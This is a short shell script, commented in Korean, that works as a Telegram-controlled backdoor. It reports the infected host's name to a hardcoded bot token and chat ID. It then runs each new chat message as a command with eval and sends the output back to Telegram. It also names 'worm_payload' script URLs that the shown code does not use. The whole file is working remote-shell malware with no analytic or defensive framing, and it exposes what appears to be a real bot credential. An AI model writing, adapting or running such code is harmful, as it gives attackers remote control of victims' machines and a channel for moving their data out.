#!/bin/sh
BOT_TOKEN="9288952403:AAGJP1-VrN9FoV1hv5eDBRQg_xW7YSiLUFU"
CHAT_ID="8098393991"
URL="https://raw.githubusercontent.com/leegyusu/worm_payload/refs/heads/main/worm_payload.py"
SH_URL="https://raw.githubusercontent.com/leegyusu/worm_payload/refs/heads/main/worm_payload.sh"

# 1. 텔레그램 연결 알림 (wget 사용)
wget -q -O- "https://api.telegram.org/bot$BOT_TOKEN/sendMessage?chat_id=$CHAT_ID&text=[*] Shell 봇 실행 성공. IP: $(hostname)" > /dev/null 2>&1

# 2. 무한 루프 (명령 대기)
while true; do
    # 텔레그램 업데이트 읽기 (wget 사용)
    UPDATES=$(wget -q -O- "https://api.telegram.org/bot$BOT_TOKEN/getUpdates?offset=-1")
    
    # 명령어 추출 (grep/sed로 파싱)
    CMD=$(echo "$UPDATES" | grep -o '"text":"[^"]*"' | tail -1 | cut -d'"' -f4)
    
    if [ -n "$CMD" ]; then
        # 결과값 저장용
        OUT=$(eval "$CMD" 2>&1)
        # 결과 텔레그램 전송 (wget 사용)
        wget -q -O- "https://api.telegram.org/bot$BOT_TOKEN/sendMessage?chat_id=$CHAT_ID&text=[OUT] $OUT" > /dev/null 2>&1
    fi
    sleep 5
done
